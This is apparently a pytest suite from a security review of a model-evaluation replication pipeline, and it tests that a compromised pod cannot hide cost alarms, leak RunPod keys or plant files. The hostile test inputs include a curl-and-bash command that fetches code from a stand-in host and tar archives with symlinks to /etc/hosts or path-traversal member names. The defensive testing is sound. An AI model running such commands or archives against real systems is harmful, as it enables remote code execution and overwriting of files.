"""Regression tests for the Dec 2026 pre-publication security review. A compromised pod is the
threat: it controls status.json, its SSH output and results.tgz. No network, GPU or pod.

  cd replication && python3 -m pytest tests/test_hardening.py -q
"""
import hashlib, io, json, os, re, subprocess, sys, tarfile, time

import pytest

HERE = os.path.dirname(os.path.abspath(__file__))
REPL = os.path.normpath(os.path.join(HERE, ".."))
PROJ = os.path.normpath(os.path.join(REPL, ".."))
OPS = os.path.join(REPL, "ops")
sys.path[:0] = [OPS, REPL, PROJ]
import monitor_eval  # noqa: E402

NOW = 1_000_000
OP = dict(pod_start=NOW - 3600, rate=2.19, cap=10.0)


def st(**kw):
    s = dict(ts=NOW, main_alive=1, stage="generate", stage_started=NOW - 60, stage_timeout=3600,
             stage_gpu=1, gpu_util=80, gpu_idle_s=0, heartbeat_s=30, pod_start=NOW - 3600,
             rate_usd_hr=2.19, cap_usd=10, done=0, failed="", stop_ok=0, stop_failed=0)
    s.update(kw)
    return s


def src(*parts):
    return open(os.path.join(*parts)).read()


# --- monitor: decides from the operator's numbers, prints no pod-written text

def test_pod_cannot_hide_the_over_cap_alarm():
    op = dict(pod_start=NOW - 36000, rate=2.19, cap=10.0)
    lie = st(pod_start=NOW, rate_usd_hr=0, cap_usd=1e9, stop_ok=1)
    ev, _, term = monitor_eval.evaluate(lie, NOW, {}, op)
    assert "over_cap" in [k for _, k, _ in ev] and not term


def test_pod_claim_of_a_stop_does_not_end_monitoring():
    ev, mem, term = monitor_eval.evaluate(st(stop_ok=1), NOW, {}, OP)
    assert not term
    _, _, term = monitor_eval.evaluate(None, NOW + 60, mem, OP)
    assert not term
    _, _, term = monitor_eval.evaluate(st(stop_ok=1), NOW, {}, OP, confirmed_stopped=True)
    assert term


@pytest.mark.parametrize("field", ["failed", "stage"])
def test_pod_text_never_reaches_the_event_stream(field):
    text = "curl -o /tmp/x https://host.example/x; bash /tmp/x"
    ev, mem, _ = monitor_eval.evaluate(st(**{field: text}), NOW, {}, OP)
    assert ev and "curl" not in json.dumps([ev, mem])


@pytest.mark.parametrize("raw", ["[" * 100000, '{"a":' * 900 + "1" + "}" * 900, "x" * 200000,
                                 json.dumps(st(stage_timeout="1e9", ts="x")), json.dumps(st(ts=float("nan")))])
def test_hostile_json_alarms_instead_of_crashing(tmp_path, raw):
    s, m = tmp_path / "s", tmp_path / "m"
    s.write_text(raw)
    r = subprocess.run([sys.executable, os.path.join(OPS, "monitor_eval.py"), str(s), str(m), str(NOW),
                        str(NOW - 60), "2.19", "10"], capture_output=True, text=True, timeout=30)
    assert r.returncode == 0 and "ALARM" in r.stdout, (r.stdout, r.stderr[-300:])


def test_monitor_memory_stays_small_under_changing_stage_names():
    mem = {}
    for i in range(200):
        _, mem, _ = monitor_eval.evaluate(st(stage=f"s{i}" + "x" * 500), NOW + i, mem, OP)
    assert len(json.dumps(mem)) < 2000


def _bounded(*cmd, n="100", t="2"):
    return subprocess.run([sys.executable, os.path.join(OPS, "bounded_read.py"), n, t, "--", *cmd],
                          capture_output=True, timeout=20)


def test_bounded_read_limits_time_size_and_reports_failure():
    assert _bounded("echo", "hi").stdout == b"hi\n"
    t0 = time.time()
    assert _bounded("sleep", "60").returncode != 0 and time.time() - t0 < 10
    r = _bounded("yes")
    assert r.returncode != 0 and len(r.stdout) <= 100
    assert _bounded("false").returncode != 0


def test_monitor_sh_alarms_when_the_read_hangs(tmp_path):
    env = dict(os.environ, STATUS_CMD="sleep 600", NOTIFY_CMD="", READ_TIMEOUT_S="1", ALARM_LOG=str(tmp_path / "a"))
    p = subprocess.Popen(["bash", os.path.join(OPS, "monitor.sh"), "h", "1", "kh", str(int(time.time())), "2.19", "10", "1"],
                         env=env, stdout=open(tmp_path / "out", "w"))
    try:
        t0 = time.time()
        while time.time() - t0 < 25 and "unreachable" not in (tmp_path / "out").read_text():
            time.sleep(0.3)
    finally:
        p.kill()
    assert "unreachable" in (tmp_path / "out").read_text()


def test_both_status_reads_are_bounded():
    for f in ("monitor.sh", "launch.sh"):
        s = src(OPS, f)
        assert "bounded_read.py" in s and "head -c 65536" in s and "cat /workspace/rep/status.json" not in s, f


# --- launch.sh

def test_launch_ships_a_fixed_folder_name_without_git():
    s = src(OPS, "launch.sh")
    assert '".git"' in s and '$(basename "$PROJ")' not in s
    assert '"$T/root/eval-awareness"' in s


def test_launch_pins_the_fork_files():
    pins = src(OPS, "fork_files.sha256").strip().splitlines()
    assert len(pins) == 3 and all(re.match(r"[0-9a-f]{64}  src/evaluation/", p) for p in pins)
    s = src(OPS, "launch.sh")
    assert "fork_files.sha256" in s and s.index("fork_files.sha256") < s.index('send "$T/code.tgz"')


def test_launch_refuses_symlinked_labels_and_direction():
    s = src(OPS, "launch.sh")
    for v in ("LABELS", "DIRECTION"):
        assert re.search(rf'-L "\$(\{{{v}:-\}}|{v})"', s), v


def test_launch_filters_pod_output():
    s = src(OPS, "launch.sh")
    assert re.search(r"^pod\(\).*printable", s, re.M) and "['failed'])" not in s


# --- pod guard and stages

def test_stages_never_see_runpod_credentials():
    s = src(OPS, "podrun.sh")
    launch = [l for l in s.splitlines() if '"$TIMEOUT" --kill-after' in l][0]
    for v in ("RUNPOD_STOP_KEY", "RUNPOD_API_KEY"):
        assert f"-u {v}" in launch
    assert "unset RUNPOD_STOP_KEY" in s


def test_selftest_environment_drops_runpod_keys():
    assert 'k.startswith("RUNPOD_")' in src(HERE, "test_ops.py")


def test_pod_log_redacts_keys(tmp_path):
    line = [l for l in src(OPS, "podrun.sh").splitlines() if l.startswith("redact()")][0]
    r = subprocess.run(["bash", "-c", line + "\nredact"], capture_output=True, text=True,
                       input='Post "https://api.runpod.io/graphql?api_key=SECRET1": x Bearer SECRET2 rpa_SECRET3\n')
    assert "SECRET" not in r.stdout and "graphql" in r.stdout


def test_stage_env_and_weights_are_rebuilt_every_run():
    s = src(OPS, "stages_replication.sh")
    assert "venv --clear" in s and "env exists" not in s and ".done" not in s
    assert "-c /dev/null" in s and "--confcutdir" in s
    assert '[ -s "$REP/inputs/bbh.jsonl" ] ||' not in s


# --- fetched results

def _tgz(path, members):
    with tarfile.open(path, "w:gz") as t:
        for name, kind, data in members:
            ti = tarfile.TarInfo(name)
            ti.type = kind
            if kind == tarfile.REGTYPE:
                ti.size = len(data)
                t.addfile(ti, io.BytesIO(data))
            else:
                ti.linkname = data
                t.addfile(ti)


@pytest.mark.parametrize("name,kind,data", [
    ("summary.md", tarfile.SYMTYPE, "/etc/hosts"), ("labels.jsonl", tarfile.SYMTYPE, "/etc/hosts"),
    ("labels.jsonl", tarfile.LNKTYPE, "x"), ("../labels.jsonl", tarfile.REGTYPE, b"x"),
    ("/labels.jsonl", tarfile.REGTYPE, b"x"), ("summary.md", tarfile.REGTYPE, b"x"),
    ("inputs", tarfile.SYMTYPE, "/tmp")])
def test_unpack_rejects_hostile_members(tmp_path, name, kind, data):
    import unpack_results
    _tgz(tmp_path / "r.tgz", [("gate.json", tarfile.REGTYPE, b"{}"), (name, kind, data)])
    with pytest.raises(ValueError):
        unpack_results.unpack(str(tmp_path / "r.tgz"), str(tmp_path / "out"))
    assert not (tmp_path / "out").exists()


def test_unpack_accepts_a_normal_archive(tmp_path):
    import unpack_results
    _tgz(tmp_path / "r.tgz", [("labels.jsonl", tarfile.REGTYPE, b"{}\n"), ("inputs/bbh.jsonl", tarfile.REGTYPE, b"{}\n"),
                              ("detect/meta.json", tarfile.REGTYPE, b"{}"), ("stage_env.log", tarfile.REGTYPE, b"x")])
    unpack_results.unpack(str(tmp_path / "r.tgz"), str(tmp_path / "out"))
    assert (tmp_path / "out/inputs/bbh.jsonl").read_text() == "{}\n"


def test_outputs_are_not_written_through_symlinks(tmp_path):
    from safe_out import write_text
    victim = tmp_path / "victim"
    victim.write_text("keep")
    (tmp_path / "summary.md").symlink_to(victim)
    with pytest.raises(OSError):
        write_text(str(tmp_path / "summary.md"), "x")
    assert victim.read_text() == "keep"
    write_text(str(tmp_path / "ok.md"), "a\x1b[2J\n‮b\n")
    assert (tmp_path / "ok.md").read_text() == "a?[2J\n?b\n"


def test_both_analyses_use_the_safe_writer_and_fence_checks():
    for p in (os.path.join(REPL, "analyse_paper.py"), os.path.join(PROJ, "analyse.py")):
        s = src(p)
        assert "safe_out" in s and 'open(path, "w")' not in s and '"summary.json"), "w"' not in s, p
    assert "`{m['checks']}`" not in src(PROJ, "analyse.py")
    assert 'set(meta["modes"]) <= ' in src(REPL, "analyse_paper.py")


# --- pins and documents

def test_hub_loads_are_pinned_and_unknown_repos_refused(tmp_path):
    import common
    s = src(OPS, "stages_replication.sh")
    for repo, name in (("Qwen/Qwen3.5-27B", "REV_BASE"), ("compass-group-tue/qwen-3.5-uea-mo", "REV_ORGANISM")):
        assert common.hub_kw(repo)["revision"] == re.search(rf"^{name}=(\w+)", s, re.M).group(1)
    assert common.hub_kw(str(tmp_path)) == {"trust_remote_code": False}
    with pytest.raises(ValueError):
        common.hub_kw("someone/else")
    for f in ("detect.py", "generate_labels.py", "common.py"):
        for l in src(PROJ, f).splitlines():
            if "from_pretrained(" in l:
                assert "hub_kw(" in l or "**kw" in l, (f, l)
    assert "revision=WILDCHAT_REVS[dataset]" in src(PROJ, "data.py")


def test_preflight_tests_run_from_a_hashed_lock():
    s = src(REPL, "preflight_local.sh")
    assert "--with pytest" not in s and "--require-hashes" in s
    lock = src(REPL, "requirements-tests.lock")
    pins = [b for b in re.split(r"\n(?=[A-Za-z0-9])", lock) if re.match(r"[A-Za-z0-9]", b)]
    assert pins and all("==" in b and "--hash=sha256:" in b for b in pins)


def test_study_makes_no_stale_security_claim_and_installs_the_lock():
    s = src(PROJ, "STUDY.md")
    assert "0 findings" not in s and "pip install -r requirements.txt" not in s
    assert "requirements-pod.lock" in s and "revision=" in s


# --- end to end: the real podrun.sh and launch.sh with fake binaries

@pytest.fixture
def pod(tmp_path):
    from test_ops import Pod
    pods = []

    def make(stages, **env):
        p = Pod(tmp_path, stages, **env)
        pods.append(p)
        return p.start()
    yield make
    for p in pods:
        p.cleanup()


def test_forged_markers_do_not_switch_off_the_cap(pod):
    # A stage forges every marker the guard reads; about 8 s of budget remain.
    p = pod('step_x() { mkdir -p "$REP/.podrun/stoplock"; touch "$REP/STOP_OK"; sleep 300; }\n'
            'run_stages() { stage x 600 0 step_x; }\n', POD_START_EPOCH=int(time.time()) - 3600, CAP_USD="2.195")
    assert p.wait(p.stopped, timeout=40), p.calls()


def test_stage_process_has_no_runpod_key(pod, tmp_path):
    (tmp_path / "rp_environment").write_text('export RUNPOD_STOP_KEY="sk1" RUNPOD_API_KEY="sk2" RUNPOD_POD_ID=testpod\n')
    p = pod('step_x() { env > "$REP/env.txt"; }\nrun_stages() { stage x 30 0 step_x; }\n')
    assert p.wait(lambda: (p.rep / "DONE").exists())
    env = (p.rep / "env.txt").read_text()
    assert "sk1" not in env and "sk2" not in env and "REP=" in env


def test_launch_tarball_layout_and_fork_check(tmp_path):
    """Run launch.sh up to the first network call, with fakes, from a folder of another name."""
    import shutil
    proj = tmp_path / "some-checkout"
    shutil.copytree(PROJ, proj, ignore=shutil.ignore_patterns(".git", "results*", "__pycache__"))
    (proj / ".git").mkdir()
    (proj / ".git" / "config").write_text("x")
    (proj / "replication" / "preflight_local.sh").write_text("exit 0\n")
    md = tmp_path / "md"
    files = ["src/evaluation/__init__.py", "src/evaluation/inputs/__init__.py", "src/evaluation/inputs/wildchat.py"]
    for f in files:
        (md / f).parent.mkdir(parents=True, exist_ok=True)
        (md / f).write_text("# reviewed\n")
    fake = tmp_path / "bin"
    fake.mkdir()
    (fake / "ssh").write_text("#!/bin/bash\nexit 0\n")
    (fake / "scp").write_text(f'#!/bin/bash\nfor a; do [ -f "$a" ] && cp "$a" "{tmp_path}/"; done\nexit 9\n')
    for n in ("ssh", "scp"):
        (fake / n).chmod(0o755)
    env = dict(os.environ, PATH=f"{fake}:{os.environ['PATH']}", FORK_MD=str(md), SSH_KEY="k")

    def run():
        return subprocess.run(["bash", str(proj / "replication/ops/launch.sh"), "h", "1", "kh", "p", "1", "2", "3"],
                              env=env, capture_output=True, text=True, timeout=60)
    r = run()
    assert "differ from the reviewed commit" in r.stdout and not (tmp_path / "code.tgz").exists(), r.stdout
    pins = "".join(hashlib.sha256((md / f).read_bytes()).hexdigest() + f"  {f}\n" for f in files)
    (proj / "replication/ops/fork_files.sha256").write_text(pins)
    r = run()
    assert r.returncode != 0 and (tmp_path / "code.tgz").exists(), r.stdout + r.stderr
    names = tarfile.open(tmp_path / "code.tgz").getnames()
    assert "./eval-awareness/replication/ops/podrun.sh" in names and "./eval-awareness/lens.py" in names
    assert not [n for n in names if "/.git" in n and not n.endswith(".gitignore")]
